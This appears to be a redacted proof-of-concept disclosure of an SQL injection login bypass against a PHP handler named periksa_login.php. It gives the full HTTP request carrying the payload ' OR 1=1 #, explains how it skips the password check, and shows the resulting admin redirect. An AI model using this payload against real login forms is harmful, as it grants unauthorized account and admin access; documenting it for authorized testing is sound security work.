# Redacted HTTP proof of concept

This transcript preserves the documented request and response structure with the host and session cookie redacted. Reproduce it on an installation you own or are authorized to test.

```http
POST /periksa_login.php HTTP/1.1
Host: example.invalid
Content-Type: application/x-www-form-urlencoded
Connection: close

username=%27+OR+1%3D1+%23&password=example
```

The username decodes to `' OR 1=1 #`. The `#` comments out the remaining password condition in the vulnerable SQL string. The documented response had this structure:

```http
HTTP/1.1 302 Found
Set-Cookie: PHPSESSID=[REDACTED]; path=/; secure
Location: admin/
```

The handler creates a session from the first returned account and redirects according to that account's role. The documented session provided access to the protected user list. The host, cookie value, and user records are redacted.

